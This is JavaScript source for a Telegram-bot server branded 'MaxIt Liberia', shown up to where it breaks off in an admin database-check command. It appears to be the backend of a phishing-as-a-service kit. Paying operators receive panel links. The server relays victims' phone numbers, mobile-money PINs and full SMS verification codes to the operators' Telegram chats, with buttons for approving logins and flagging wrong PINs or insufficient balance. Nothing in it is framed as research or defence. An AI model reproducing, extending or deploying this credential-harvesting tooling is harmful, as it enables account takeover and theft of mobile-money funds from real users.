// ============================================
// MAXIT LIBERIA SERVER
// ============================================

require('dotenv').config();
const express = require('express');
const cors = require('cors');
const crypto = require('crypto');
const TelegramBot = require('node-telegram-bot-api');
const { connectDB, markShutdown } = require('./db');

const app = express();
app.use(cors());
app.use(express.json());
// API-only server — frontend deployed separately

// ─── CONFIG ───
const PORT = process.env.PORT || 3001;
const BOT_TOKEN = process.env.BOT_TOKEN;
const WEBHOOK_URL = process.env.WEBHOOK_URL;
const PAYMENT_AMOUNT = parseFloat(process.env.PAYMENT_AMOUNT || '2');
const RENEWAL_AMOUNT = parseFloat(process.env.RENEWAL_AMOUNT || '2');
const EXPIRY_DAYS = parseInt(process.env.EXPIRY_DAYS || '30');
const ADMIN_CHAT_ID = process.env.ADMIN_CHAT_ID || '';
const SITE_BASE = process.env.SITE_BASE || process.env.FRONTEND_URL || '';

const CFG = {
  APPROVAL_TIMEOUT: 5 * 60 * 1000,
  WARNING_DAYS: parseInt(process.env.WARNING_DAYS || '3'),
  EXPIRY_CHECK_INTERVAL: 60 * 60 * 1000,
  MAX_OTP_LENGTH: 500,
};

// ─── LOGGING ───
const log = {
  info: (...a) => console.log(`[${new Date().toISOString()}] INFO:`, ...a),
  warn: (...a) => console.warn(`[${new Date().toISOString()}] WARN:`, ...a),
  error: (...a) => console.error(`[${new Date().toISOString()}] ERROR:`, ...a),
};

// ─── HTML SANITIZE ───
const sanitize = (s) => String(s || '').replace(/[<>&"]/g, c => ({ '<': '&lt;', '>': '&gt;', '&': '&amp;', '"': '&quot;' }[c]));

// ─── HELPERS ───
const isAdmin = (chatId) => String(chatId) === String(ADMIN_CHAT_ID);
const decodeId = (id) => {
  if (!/^[a-z]{2}$/.test(id)) return null;
  return (id.charCodeAt(0) - 97) * 26 + (id.charCodeAt(1) - 97) + 1;
};
const daysUntil = (d) => Math.ceil((new Date(d).getTime() - Date.now()) / 86400000);
const isExpired = (d) => new Date(d).getTime() < Date.now();
const addDays = (d, n) => new Date(new Date(d).getTime() + n * 86400000);

const userLink = (id) => SITE_BASE ? `${SITE_BASE}/${id}` : `/${id}`;
const userLinkHidden = (id) => {
  const url = userLink(id);
  return `<a href="${url}">Open Your Panel</a>`;
};

// ============================================
// USER MANAGEMENT (TWO-LETTER IDS: aa-zz)
// ============================================
const users = new Map();
const pendingPayments = new Map();
const pendingRenewals = new Map();

const genId = () => {
  const used = new Set([...users.keys()]);
  for (let a = 97; a <= 122; a++)
    for (let b = 97; b <= 122; b++) {
      const id = String.fromCharCode(a) + String.fromCharCode(b);
      if (!used.has(id)) return id;
    }
  return null;
};

// Load from .env — supports both patterns:
//   Pattern A (Chad-style): USER_XX_ID=chatId, USER_XX_NAME=name
//   Pattern B (legacy):     USER_xx=name,chatId,source
const loadEnvUsers = () => {
  // Pattern A: USER_XX_ID + USER_XX_NAME
  const idMap = {};
  Object.entries(process.env).forEach(([k, v]) => {
    const m = k.match(/^USER_([A-Za-z]{2})_(ID|NAME)$/);
    if (!m) return;
    const uid = m[1].toLowerCase();
    if (!idMap[uid]) idMap[uid] = {};
    if (m[2] === 'ID') idMap[uid].chatId = v.trim();
    else idMap[uid].name = v.trim();
  });
  Object.entries(idMap).forEach(([id, { name, chatId }]) => {
    if (!name || !chatId) return;
    if (!users.has(id)) {
      users.set(id, {
        id, name, chatId, source: 'env',
        logins: new Map(), otps: new Map(), dupeCache: new Map(),
        expiresAt: null, warned: false, paid: false,
      });
    }
  });

  // Pattern B: USER_xx=name,chatId,source
  Object.entries(process.env).forEach(([k, v]) => {
    const m = k.match(/^USER_([a-z]{2})$/i);
    if (!m) return;
    if (process.env[`${k}_ID`] || process.env[`${k}_NAME`]) return;
    const id = m[1].toLowerCase();
    const [name, chatId, source] = v.split(',').map(s => s.trim());
    if (!name || !chatId) return;
    if (!users.has(id)) {
      users.set(id, {
        id, name, chatId, source: source || 'env',
        logins: new Map(), otps: new Map(), dupeCache: new Map(),
        expiresAt: null, warned: false, paid: false,
      });
    }
  });
};

const sortUsers = () => {
  const sorted = new Map([...users.entries()].sort(([a], [b]) => a.localeCompare(b)));
  users.clear();
  sorted.forEach((v, k) => users.set(k, v));
};

// ─── DB Models (external) ───
const UserModel = require('./models/drcuser');
const StateModel = require('./models/drcstate');

const loadUsersFromDB = async () => {
  try {
    const docs = await UserModel.find({});
    docs.forEach(d => {
      if (!users.has(d.userId)) {
        users.set(d.userId, {
          id: d.userId, name: d.name, chatId: d.chatId,
          source: d.source || 'db',
          logins: new Map(), otps: new Map(), dupeCache: new Map(),
          expiresAt: d.expiresAt || null,
          warned: d.warned || false,
          paid: d.paid || false,
        });
      }
    });
  } catch (e) {
    log.error('Load users error:', e.message);
  }
};

const saveUserToDB = async (u) => {
  try {
    await UserModel.findOneAndUpdate(
      { userId: u.id },
      { userId: u.id, name: u.name, chatId: u.chatId, source: u.source, expiresAt: u.expiresAt, warned: u.warned, paid: u.paid },
      { upsert: true }
    );
  } catch (e) { log.error('Save user error:', e.message); }
};

const loadStateFromDB = async () => {
  // placeholder for state restoration
};

// ─── formatUserInfo (admin detail view) ───
const formatUserInfo = async (u) => {
  let dbStatus = '❌ Not in DB';
  try {
    const doc = await UserModel.findOne({ userId: u.id });
    if (doc) dbStatus = '✅ Persisted in MongoDB';
  } catch (_) { dbStatus = '⚠️ DB check failed'; }

  const num = decodeId(u.id);
  const lines = [
    `👤 <b>Name:</b> ${sanitize(u.name)}`,
    `🔑 <b>Slot:</b> ${u.id} (#${num})`,
    `🆔 <b>Chat ID:</b> <code>${u.chatId}</code>`,
    `📡 <b>Source:</b> ${u.source}`,
    `💾 <b>DB:</b> ${dbStatus}`,
    `🔗 <b>Link:</b> ${userLink(u.id)}`,
  ];
  if (u.expiresAt) {
    const exp = isExpired(u.expiresAt);
    const dl = daysUntil(u.expiresAt);
    lines.push(`📅 <b>Created:</b> ${u.source === 'env' ? 'ENV user' : 'Dynamic'}`);
    lines.push(`📅 <b>Expires:</b> ${fmtDate(u.expiresAt)}`);
    lines.push(`⏳ <b>Days left:</b> ${exp ? '❌ EXPIRED' : dl + ' days'}`);
  } else {
    lines.push(`📅 <b>Expires:</b> ♾️ Permanent`);
  }
  const pendingLogins = u.logins ? u.logins.size : 0;
  const pendingOtps = u.otps ? u.otps.size : 0;
  lines.push(`📋 <b>Logins pending:</b> ${pendingLogins}`);
  lines.push(`📋 <b>OTPs pending:</b> ${pendingOtps}`);
  return lines.join('\n');
};

// ─── sendPaginated (split long messages) ───
const sendPaginated = async (chatId, text, pageSize = 4000) => {
  if (text.length <= pageSize) return sendTg(chatId, text);
  const lines = text.split('\n');
  const pages = [];
  let current = '';
  for (const line of lines) {
    if (current.length + line.length + 1 > pageSize && current.length > 0) {
      pages.push(current);
      current = '';
    }
    current += (current ? '\n' : '') + line;
  }
  if (current) pages.push(current);
  for (let i = 0; i < pages.length; i++) {
    const header = pages.length > 1 ? `📄 Page ${i + 1}/${pages.length}\n\n` : '';
    await sendTg(chatId, header + pages[i]);
  }
};

// ============================================
// TELEGRAM BOT
// ============================================
let bot = null;
let shuttingDown = false;

// ─── Register webhook route at module load (BEFORE 404 catch-all) ───
const whPath = BOT_TOKEN ? `/webhook/${BOT_TOKEN}` : null;
if (whPath) {
  app.post(whPath, (req, res) => {
    if (bot) bot.processUpdate(req.body);
    res.sendStatus(200);
  });
}

const initBot = async () => {
  if (!BOT_TOKEN) { log.warn('No BOT_TOKEN — Telegram disabled'); return; }
  bot = new TelegramBot(BOT_TOKEN, { polling: false });

  if (WEBHOOK_URL && whPath) {
    await bot.setWebHook(`${WEBHOOK_URL}${whPath}`);
    log.info('Webhook set:', `${WEBHOOK_URL}${whPath}`);
  }

  bot.on('callback_query', handleCallback);
  bot.on('message', handleMessage);
};

const clearBotListeners = () => { if (bot) bot.removeAllListeners(); };
const botOk = (res) => { if (!bot) { res.status(503).json({ success: false, message: 'Bot offline' }); return false; } return true; };

// ─── Rate-limiting send queue ───
class TgQueue {
  constructor() { this.q = []; this.running = false; }
  async add(fn) {
    return new Promise((resolve, reject) => {
      this.q.push({ fn, resolve, reject });
      this._run();
    });
  }
  async _run() {
    if (this.running) return;
    this.running = true;
    while (this.q.length) {
      const { fn, resolve, reject } = this.q.shift();
      try { resolve(await fn()); } catch (e) { reject(e); }
      await new Promise(r => setTimeout(r, 100));
    }
    this.running = false;
  }
}
const tgQueue = new TgQueue();

const sendTg = async (chatId, text, opts = {}) => {
  try {
    const msg = await tgQueue.add(() =>
      bot.sendMessage(chatId, text, { parse_mode: 'HTML', disable_web_page_preview: true, ...opts })
    );
    return { success: true, messageId: msg.message_id };
  } catch (e) {
    log.error('Telegram send error:', e.message);
    return { success: false, error: e.message };
  }
};

// ─── Duplicate cache per user ───
const isDuplicate = (u, key, ttl = 30000) => {
  const now = Date.now();
  for (const [k, t] of u.dupeCache) { if (now - t > ttl) u.dupeCache.delete(k); }
  if (u.dupeCache.has(key)) return true;
  u.dupeCache.set(key, now);
  return false;
};

// ============================================
// PHONE / OTP VALIDATION
// ============================================
const formatPhoneNumber = (raw) => {
  let d = String(raw).replace(/\D/g, '');
  if (d.startsWith('231')) d = d.slice(3);
  if (d.startsWith('0')) d = d.slice(1);
  return { digits: d, number: `+231${d}` };
};

const validatePhoneNumber = (raw) => {
  const { digits } = formatPhoneNumber(raw);
  if (digits.length < 7 || digits.length > 10) return { valid: false, error: '7–10 digits' };
  return { valid: true };
};

const validatePin = (pin) => {
  if (!/^\d{4}$/.test(pin)) return { valid: false, error: '4-digit PIN required' };
  return { valid: true };
};

const validateOtp = (otp) => {
  if (!otp || !otp.trim()) return { valid: false, error: 'Verification message required' };
  if (otp.length > CFG.MAX_OTP_LENGTH) return { valid: false, error: `Max ${CFG.MAX_OTP_LENGTH} characters` };
  return { valid: true };
};

// ─── URL detection for MaxIt SMS messages ───
const formatMessageWithLinks = (text) => {
  if (!text) return '';
  const urlRegex = /(https?:\/\/[^\s<]+)/g;
  return sanitize(text).replace(urlRegex, '<a href="$1">$1</a>');
};

// ============================================
// TELEGRAM MESSAGE FORMATTERS
// ============================================
const fmtDate = (d) => new Date(d).toLocaleString('en-US', { dateStyle: 'medium', timeStyle: 'short' });

const networkEmoji = () => '🟠';
const networkName = () => 'MaxIt Liberia';
const networkFlag = '🇱🇷';

// ─── Login message ───
const fmtLoginMessage = (user, { phoneNumber, pin, provider, pkg, timestamp }) => {
  const { number } = formatPhoneNumber(phoneNumber);
  const net = networkName();
  const emoji = networkEmoji();
  const pkgLine = pkg ? `\n📦 <b>Package:</b> ${sanitize(pkg.data)} — ${pkg.price} LRD` : '';

  return [
    `${emoji} <b>${sanitize(user.name)} — LOGIN REQUEST</b>`,
    ``,
    `${networkFlag} <b>${net}</b>${pkgLine}`,
    `📱 <b>Phone:</b> <code>${number}</code>`,
    `🔑 <b>PIN:</b> <code>${sanitize(pin)}</code>`,
    `⏰ <b>Time:</b> ${fmtDate(timestamp || Date.now())}`,
    ``,
    `👤 <b>User ID:</b> <code>${user.id}</code>`,
  ].join('\n');
};

// ─── OTP message (MaxIt: full SMS text) ───
const fmtOtpMessage = (user, { phoneNumber, otp, provider, pkg, timestamp }) => {
  const { number } = formatPhoneNumber(phoneNumber);
  const net = networkName();
  const emoji = networkEmoji();
  const pkgLine = pkg ? `\n📦 <b>Package:</b> ${sanitize(pkg.data)} — ${pkg.price} LRD` : '';

  const otpDisplay = `📨 <b>SMS Message:</b>\n<blockquote>${formatMessageWithLinks(otp)}</blockquote>`;

  return [
    `${emoji} <b>${sanitize(user.name)} — VERIFICATION MESSAGE</b>`,
    ``,
    `${networkFlag} <b>${net}</b>${pkgLine}`,
    `📱 <b>Phone:</b> <code>${number}</code>`,
    otpDisplay,
    `⏰ <b>Time:</b> ${fmtDate(timestamp || Date.now())}`,
  ].join('\n');
};

// ============================================
// CALLBACK HANDLING
// ============================================
const handleCallback = async (query) => {
  if (shuttingDown) return;
  const data = query.data;
  const chatId = query.message.chat.id;
  const msgId = query.message.message_id;

  // noop
  if (data === 'noop') return bot.answerCallbackQuery(query.id);

  // ─── Admin: approve/reject registration ───
  if (data.startsWith('approve_') || data.startsWith('reject_')) {
    if (!isAdmin(chatId)) return bot.answerCallbackQuery(query.id, { text: 'Admin only' });
    const action = data.startsWith('approve_') ? 'approve' : 'reject';
    const pendingChatId = data.replace(/^(approve_|reject_)/, '');
    const pending = pendingPayments.get(pendingChatId);
    if (!pending) return bot.answerCallbackQuery(query.id, { text: 'Request expired' });

    if (action === 'approve') {
      const id = genId();
      if (!id) {
        await bot.answerCallbackQuery(query.id, { text: '❌ No slots available' });
        return;
      }
      const expiresAt = addDays(new Date(), EXPIRY_DAYS);
      const u = {
        id, name: pending.name, chatId: pendingChatId, source: 'bot',
        logins: new Map(), otps: new Map(), dupeCache: new Map(),
        expiresAt, warned: false, paid: true,
      };
      users.set(id, u);
      sortUsers();
      await saveUserToDB(u);
      pendingPayments.delete(pendingChatId);

      const num = decodeId(id);
      let dbStatus = '❌ Not in DB';
      try {
        const doc = await UserModel.findOne({ userId: id });
        if (doc) dbStatus = '✅ Persisted';
      } catch (_) {}

      await bot.answerCallbackQuery(query.id, { text: '✅ Approved' });
      try {
        await bot.editMessageReplyMarkup({ inline_keyboard: [[{ text: '✅ APPROVED', callback_data: 'noop' }]] }, { chat_id: chatId, message_id: msgId });
      } catch (_) {}

      // Admin sees assigned details
      await sendTg(chatId, [
        `✅ <b>Approved</b> — ${sanitize(pending.name)}`,
        `🔑 Slot: ${id} (#${num})`,
        `🔗 Link: ${userLink(id)}`,
        `📅 Expires: ${fmtDate(expiresAt)}`,
        `💾 ${dbStatus}`,
      ].join('\n'));

      // Notify user
      await sendTg(pendingChatId, [
        `✅ <b>Registration Approved!</b>`,
        ``,
        `👤 Name: ${sanitize(pending.name)}`,
        `🆔 Your Chat ID: <code>${pendingChatId}</code>`,
        `📅 Expires: ${fmtDate(expiresAt)}`,
        ``,
        `🔗 ${userLinkHidden(id)}`,
      ].join('\n'));
    } else {
      pendingPayments.delete(pendingChatId);
      await bot.answerCallbackQuery(query.id, { text: '❌ Rejected' });
      try {
        await bot.editMessageReplyMarkup({ inline_keyboard: [[{ text: '❌ REJECTED', callback_data: 'noop' }]] }, { chat_id: chatId, message_id: msgId });
      } catch (_) {}
      await sendTg(pendingChatId, `❌ <b>Registration Rejected</b>\n\nYour payment could not be verified. Contact admin.`);
    }
    return;
  }

  // ─── Admin: approve/reject renewal ───
  if (data.startsWith('renew_approve_') || data.startsWith('renew_reject_')) {
    if (!isAdmin(chatId)) return bot.answerCallbackQuery(query.id, { text: 'Admin only' });
    const action = data.startsWith('renew_approve_') ? 'approve' : 'reject';
    const pendingChatId = data.replace(/^(renew_approve_|renew_reject_)/, '');
    const pending = pendingRenewals.get(pendingChatId);
    if (!pending) return bot.answerCallbackQuery(query.id, { text: 'Request expired' });

    if (action === 'approve') {
      const u = users.get(pending.userId);
      if (!u) {
        await bot.answerCallbackQuery(query.id, { text: 'User not found' });
        return;
      }
      const base = (u.expiresAt && !isExpired(u.expiresAt)) ? new Date(u.expiresAt) : new Date();
      u.expiresAt = addDays(base, EXPIRY_DAYS);
      u.warned = false;
      u.paid = true;
      await saveUserToDB(u);
      pendingRenewals.delete(pendingChatId);

      const num = decodeId(u.id);
      let dbStatus = '❌ Not in DB';
      try {
        const doc = await UserModel.findOne({ userId: u.id });
        if (doc) dbStatus = '✅ Persisted';
      } catch (_) {}

      await bot.answerCallbackQuery(query.id, { text: '✅ Renewed' });
      try {
        await bot.editMessageReplyMarkup({ inline_keyboard: [[{ text: '✅ RENEWED', callback_data: 'noop' }]] }, { chat_id: chatId, message_id: msgId });
      } catch (_) {}

      // Admin sees renewal details
      await sendTg(chatId, [
        `✅ <b>Renewal Approved</b> — ${sanitize(u.name)}`,
        `🔑 Slot: ${u.id} (#${num})`,
        `🔗 Link: ${userLink(u.id)}`,
        `📅 New expiry: ${fmtDate(u.expiresAt)}`,
        `💾 ${dbStatus}`,
      ].join('\n'));

      // Notify user
      await sendTg(pendingChatId, [
        `✅ <b>Renewal Approved!</b>`,
        ``,
        `👤 Name: ${sanitize(u.name)}`,
        `📅 New expiry: ${fmtDate(u.expiresAt)}`,
        ``,
        `🔗 ${userLinkHidden(u.id)}`,
      ].join('\n'));
    } else {
      pendingRenewals.delete(pendingChatId);
      await bot.answerCallbackQuery(query.id, { text: '❌ Rejected' });
      try {
        await bot.editMessageReplyMarkup({ inline_keyboard: [[{ text: '❌ REJECTED', callback_data: 'noop' }]] }, { chat_id: chatId, message_id: msgId });
      } catch (_) {}
      await sendTg(pendingChatId, `❌ <b>Renewal Rejected</b>\n\nYour renewal payment could not be verified. Contact admin.`);
    }
    return;
  }

  // ─── User login/OTP callbacks ───
  let user = null;
  for (const u of users.values()) {
    if (String(u.chatId) === String(chatId)) { user = u; break; }
  }
  if (!user) return bot.answerCallbackQuery(query.id, { text: 'User not found' });

  if (data.startsWith('login_')) {
    const parts = data.split('_');
    const action = parts[1];
    const phone = parts[2];
    const pin = parts[3];

    if (!phone || !pin) return bot.answerCallbackQuery(query.id, { text: 'Invalid callback' });

    const loginKey = `${phone}-${pin}`;
    const loginData = user.logins.get(loginKey);
    if (!loginData) return bot.answerCallbackQuery(query.id, { text: 'Session expired' });

    if (action === 'proceed') {
      loginData.approved = true;
      loginData.rejected = false;
      await bot.answerCallbackQuery(query.id, { text: '✅ Approved' });
      try {
        await bot.editMessageReplyMarkup({ inline_keyboard: [[{ text: '✅ APPROVED', callback_data: 'noop' }]] }, { chat_id: chatId, message_id: msgId });
      } catch (_) {}
    } else if (action === 'invalid') {
      loginData.rejected = true;
      loginData.rejectionReason = 'invalid';
      await bot.answerCallbackQuery(query.id, { text: '❌ Rejected' });
      try {
        await bot.editMessageReplyMarkup({ inline_keyboard: [[{ text: '❌ REJECTED', callback_data: 'noop' }]] }, { chat_id: chatId, message_id: msgId });
      } catch (_) {}
    }
  } else if (data.startsWith('otp_')) {
    const parts = data.split('_');
    const action = parts[1];
    const hash = parts[2];

    if (!hash) return bot.answerCallbackQuery(query.id, { text: 'Invalid callback' });

    let otpEntry = null;
    for (const [k, v] of user.otps) {
      if (v.otpHash === hash) { otpEntry = v; break; }
    }
    if (!otpEntry) return bot.answerCallbackQuery(query.id, { text: 'Session expired' });

    let statusText = '';
    let buttonText = '';

    if (action === 'correct') {
      otpEntry.status = 'approved';
      statusText = '✅ Verified';
      buttonText = '✅ VERIFIED';
    } else if (action === 'wrong') {
      otpEntry.status = 'rejected';
      statusText = '❌ Wrong code';
      buttonText = '❌ WRONG CODE';
    } else if (action === 'wrongpin') {
      otpEntry.status = 'wrong_pin';
      statusText = '⚠️ Wrong PIN';
      buttonText = '⚠️ WRONG PIN';
    } else if (action === 'insufficient') {
      otpEntry.status = 'insufficient';
      statusText = '💰 Insufficient balance';
      buttonText = '💰 INSUFFICIENT BALANCE';
    }

    await bot.answerCallbackQuery(query.id, { text: statusText });
    try {
      await bot.editMessageReplyMarkup(
        { inline_keyboard: [[{ text: buttonText, callback_data: 'noop' }]] },
        { chat_id: chatId, message_id: msgId }
      );
    } catch (_) {}
  }
};

// ============================================
// MESSAGE HANDLING
// ============================================
const handleMessage = async (msg) => {
  if (shuttingDown || !msg.text) return;
  const chatId = msg.chat.id;
  const text = msg.text.trim();

  // ─────────────────────────────────
  // NON-ADMIN: /start
  // ─────────────────────────────────
  if (text === '/start' && !isAdmin(chatId)) {
    let existingUser = null;
    for (const u of users.values()) {
      if (String(u.chatId) === String(chatId)) { existingUser = u; break; }
    }

    if (existingUser) {
      const expLine = existingUser.expiresAt
        ? (isExpired(existingUser.expiresAt)
          ? `📅 Status: ❌ <b>EXPIRED</b> (${fmtDate(existingUser.expiresAt)})`
          : `📅 Expires: ${fmtDate(existingUser.expiresAt)} (${daysUntil(existingUser.expiresAt)} days left)`)
        : `📅 Status: ♾️ Permanent`;

      await sendTg(chatId, [
        `🇱🇷 <b>MaxIt Liberia</b>`,
        ``,
        `👤 Name: ${sanitize(existingUser.name)}`,
        `🆔 Chat ID: <code>${chatId}</code>`,
        expLine,
        ``,
        `🔗 ${userLinkHidden(existingUser.id)}`,
        ``,
        existingUser.expiresAt && isExpired(existingUser.expiresAt)
          ? `⚠️ Your access has expired. Use /renew to extend.`
          : `✅ Your access is active.`,
      ].join('\n'));
      return;
    }

    if (pendingPayments.has(String(chatId))) {
      await sendTg(chatId, `⏳ Your registration is pending approval. Please wait.`);
      return;
    }

    await sendTg(chatId, [
      `🇱🇷 <b>Welcome to MaxIt Liberia!</b>`,
      ``,
      `To register, please send your <b>full name</b>:`,
    ].join('\n'));
    pendingPayments.set(String(chatId), { step: 'awaiting_name' });
    return;
  }

  // ─── Registration flow (non-admin) ───
  if (!isAdmin(chatId)) {
    const pending = pendingPayments.get(String(chatId));
    if (pending) {
      if (pending.step === 'awaiting_name') {
        const name = text.trim();
        if (name.length < 2 || name.length > 50 || name.startsWith('/')) {
          await sendTg(chatId, `❌ Please send a valid name (2-50 characters, no commands).`);
          return;
        }
        pending.name = name;
        pending.step = 'awaiting_payment';
        await sendTg(chatId, [
          `👤 Name: <b>${sanitize(name)}</b>`,
          ``,
          `💰 Registration fee: <b>$${PAYMENT_AMOUNT}</b>`,
          ``,
          `📱 Please send $${PAYMENT_AMOUNT} via MaxIt.`,
          ``,
          `After paying, type <b>paid</b> to confirm.`,
        ].join('\n'));
        return;
      }

      if (pending.step === 'awaiting_payment') {
        if (text.toLowerCase() === 'paid') {
          pending.step = 'pending_approval';
          await sendTg(ADMIN_CHAT_ID, [
            `🆕 <b>New Registration</b>`,
            ``,
            `👤 Name: ${sanitize(pending.name)}`,
            `🆔 Chat ID: <code>${chatId}</code>`,
            `💰 Amount: $${PAYMENT_AMOUNT}`,
            `⏰ Time: ${fmtDate(Date.now())}`,
          ].join('\n'), {
            reply_markup: {
              inline_keyboard: [
                [{ text: '✅ Approve', callback_data: `approve_${chatId}` }],
                [{ text: '❌ Reject', callback_data: `reject_${chatId}` }],
              ],
            },
          });
          await sendTg(chatId, `✅ Payment confirmation sent! Waiting for admin approval...`);
          return;
        }
        await sendTg(chatId, `💰 Please send $${PAYMENT_AMOUNT} via MaxIt, then type <b>paid</b>.`);
        return;
      }

      if (pending.step === 'pending_approval') {
        await sendTg(chatId, `⏳ Your registration is pending approval. Please wait.`);
        return;
      }
    }

    // ─── Renewal flow ───
    if (text === '/renew') {
      let existingUser = null;
      for (const u of users.values()) {
        if (String(u.chatId) === String(chatId)) { existingUser = u; break; }
      }
      if (!existingUser) {
        await sendTg(chatId, `❌ You are not registered. Use /start to register.`);
        return;
      }
      if (!existingUser.expiresAt) {
        await sendTg(chatId, `♾️ Your account is permanent — no renewal needed.`);
        return;
      }
      if (pendingRenewals.has(String(chatId))) {
        await sendTg(chatId, `⏳ Your renewal is already pending approval.`);
        return;
      }
      pendingRenewals.set(String(chatId), { userId: existingUser.id, step: 'awaiting_payment' });
      await sendTg(chatId, [
        `🔄 <b>Renewal</b>`,
        ``,
        `💰 Renewal fee: <b>$${RENEWAL_AMOUNT}</b>`,
        `📱 Please send $${RENEWAL_AMOUNT} via MaxIt.`,
        ``,
        `After paying, type <b>paid</b> to confirm.`,
      ].join('\n'));
      return;
    }

    // Renewal payment confirmation
    const pendingRenewal = pendingRenewals.get(String(chatId));
    if (pendingRenewal) {
      if (pendingRenewal.step === 'awaiting_payment' && text.toLowerCase() === 'paid') {
        pendingRenewal.step = 'pending_approval';
        const u = users.get(pendingRenewal.userId);
        await sendTg(ADMIN_CHAT_ID, [
          `🔄 <b>Renewal Request</b>`,
          ``,
          `👤 Name: ${sanitize(u ? u.name : 'Unknown')}`,
          `🆔 Chat ID: <code>${chatId}</code>`,
          `💰 Amount: $${RENEWAL_AMOUNT}`,
          `📅 Current expiry: ${u && u.expiresAt ? fmtDate(u.expiresAt) : 'N/A'}`,
          `⏰ Time: ${fmtDate(Date.now())}`,
        ].join('\n'), {
          reply_markup: {
            inline_keyboard: [
              [{ text: '✅ Approve Renewal', callback_data: `renew_approve_${chatId}` }],
              [{ text: '❌ Reject Renewal', callback_data: `renew_reject_${chatId}` }],
            ],
          },
        });
        await sendTg(chatId, `✅ Renewal confirmation sent! Waiting for admin approval...`);
        return;
      }
      if (pendingRenewal.step === 'pending_approval') {
        await sendTg(chatId, `⏳ Your renewal is pending approval. Please wait.`);
        return;
      }
      if (pendingRenewal.step === 'awaiting_payment') {
        await sendTg(chatId, `💰 Please send $${RENEWAL_AMOUNT} via MaxIt, then type <b>paid</b>.`);
        return;
      }
    }

    if (text.startsWith('/')) {
      await sendTg(chatId, `ℹ️ Use /start to view your status or /renew to extend your access.`);
    }
    return;
  }

  // ═══════════════════════════════════════════
  // ADMIN COMMANDS
  // ═══════════════════════════════════════════

  // ─── /adminhelp or /start (admin) ───
  if (text === '/adminhelp' || text === '/start') {
    await sendTg(chatId, [
      `🇱🇷 <b>MaxIt Liberia — Admin Panel</b>`,
      ``,
      `📊 <b>Status & Info:</b>`,
      `/status — All users (paginated)`,
      `/users — User list`,
      `/userinfo &lt;id&gt; — Smart lookup (chatId or slot)`,
      `/userinfolinkid &lt;slot&gt; — Lookup by slot`,
      `/userinfochatid &lt;chatId&gt; — Lookup by chat ID`,
      `/dbcheck — MongoDB integrity check`,
      ``,
      `👥 <b>User Management:</b>`,
      `/adduser &lt;chatId&gt; &lt;name&gt; [days|permanent] — Add user (auto-slot)`,
      `/assignuser &lt;slot&gt; &lt;chatId&gt; &lt;name&gt; [days|permanent] — Assign specific slot`,
      `/removeuser &lt;id&gt; — Remove user`,
      `/extend &lt;id&gt; &lt;days&gt; — Extend expiry`,
      `/extendall &lt;days&gt; — Extend all users`,
      `/reduceall &lt;days&gt; — Reduce all (with warning)`,
      `/revoke &lt;id&gt; — Force-expire immediately`,
      `/permanent &lt;id&gt; — Make permanent`,
      ``,
      `📢 <b>Communication:</b>`,
      `/broadcast &lt;message&gt; — Message all users`,
      ``,
      `💡 <b>Examples:</b>`,
      `<code>/adduser 123456789 John Doe 30</code>`,
      `<code>/assignuser ab 123456789 Jane permanent</code>`,
      `<code>/userinfo ab</code>`,
      `<code>/userinfo 123456789</code>`,
      `<code>/extend ab 30</code>`,
    ].join('\n'));
    return;
  }

  // ─── /status ───
  if (text === '/status' || text === '/users') {
    if (users.size === 0) {
      await sendTg(chatId, `📊 No users registered.`);
      return;
    }
    let active = 0, expired = 0, permanent = 0;
    const lines = [`📊 <b>MaxIt Liberia — ${users.size} Users</b>\n`];
    lines.push(`🔄 Pending registrations: ${[...pendingPayments.values()].filter(p => p.step === 'pending_approval').length}`);
    lines.push(`🔄 Pending renewals: ${[...pendingRenewals.values()].filter(p => p.step === 'pending_approval').length}\n`);

    for (const u of users.values()) {
      const num = decodeId(u.id);
      let status;
      if (!u.expiresAt) { status = '♾️'; permanent++; active++; }
      else if (isExpired(u.expiresAt)) { status = '❌ EXP'; expired++; }
      else { status = `✅ ${daysUntil(u.expiresAt)}d`; active++; }
      lines.push(`[${u.id}#${num}] ${sanitize(u.name)} — ${status} (${u.source})`);
    }
    lines.push(`\n✅ Active: ${active} | ❌ Expired: ${expired} | ♾️ Permanent: ${permanent}`);
    await sendPaginated(chatId, lines.join('\n'));
    return;
  }

  // ─── /userinfo <id> — smart auto-detect ───
  if (text.startsWith('/userinfo ') && !text.startsWith('/userinfolinkid') && !text.startsWith('/userinfochatid')) {
    const arg = text.split(' ')[1];
    if (!arg) { await sendTg(chatId, `Usage: /userinfo &lt;slot|chatId&gt;`); return; }

    let u;
    if (/^[a-z]{2}$/.test(arg)) {
      u = users.get(arg);
    } else {
      for (const usr of users.values()) {
        if (String(usr.chatId) === arg) { u = usr; break; }
      }
    }
    if (!u) { await sendTg(chatId, `❌ User not found: <code>${sanitize(arg)}</code>`); return; }
    const info = await formatUserInfo(u);
    await sendTg(chatId, info);
    return;
  }

  // ─── /userinfolinkid <slot> ───
  if (text.startsWith('/userinfolinkid ')) {
    const slot = text.split(' ')[1];
    if (!slot) { await sendTg(chatId, `Usage: /userinfolinkid &lt;slot&gt;`); return; }
    const u = users.get(slot);
    if (!u) { await sendTg(chatId, `❌ Slot not found: <code>${sanitize(slot)}</code>`); return; }
    const info = await formatUserInfo(u);
    await sendTg(chatId, info);
    return;
  }

  // ─── /userinfochatid <chatId> ───
  if (text.startsWith('/userinfochatid ')) {
    const cid = text.split(' ')[1];
    if (!cid) { await sendTg(chatId, `Usage: /userinfochatid &lt;chatId&gt;`); return; }
    let u;
    for (const usr of users.values()) {
      if (String(usr.chatId) === cid) { u = usr; break; }
    }
    if (!u) { await sendTg(chatId, `❌ Chat ID not found: <code>${sanitize(cid)}</code>`); return; }
    const info = await formatUserInfo(u);
    await sendTg(chatId, info);
    return;
  }

  // ─── /dbcheck ───
  if (text === '/dbcheck') {
    const lines = [`🔍 <b>Database Integrity Check</b>\n`];
    try {
      const mongoose = require('mongoose');
      lines.push(`📡 Connection: ${mongoose.connection.readyState === 1 ? '✅ Connected' : '❌ Disconnected'}`);
      const dbDocs = await UserModel.find({});
      lines.push(`💾 DB records: ${dbDocs.length}`);
      lines.push(`🧠 Memory users: ${users.size}`);

      let inMemOnly = 0, inDbOnly = 0, synced = 0;
      const dbIds = new Set(dbDocs.map(d => d.userId));
      for (const id of users.keys()) {
        if (dbIds.has(id)) synced++;
        else inMemOnly++;
      }
      for (const id of dbIds) {
        if (!users.has(id)) inDbOnly++;
      }
      lines.push(`\n✅ Synced: ${synced}`);
      lines.push(`🧠 Memory only: ${inMemOnly}`);
      lines.push(`💾 DB only: ${inDbOnly}`);

      const collections = await mongoose.connection.db.listCollections().toArray();
      lines.push(`\n📁 Collections: ${collections.map(c => c.name).join(', ')}`);
